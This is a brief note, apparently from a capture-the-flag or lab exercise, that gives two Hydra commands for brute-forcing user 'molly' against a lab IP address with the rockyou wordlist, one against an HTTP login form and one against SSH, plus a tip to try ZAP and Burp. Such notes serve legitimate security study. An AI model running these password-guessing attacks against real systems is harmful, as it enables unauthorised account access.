`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`


ssh
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 ssh -V `

If it's not working, try ZAP and Burp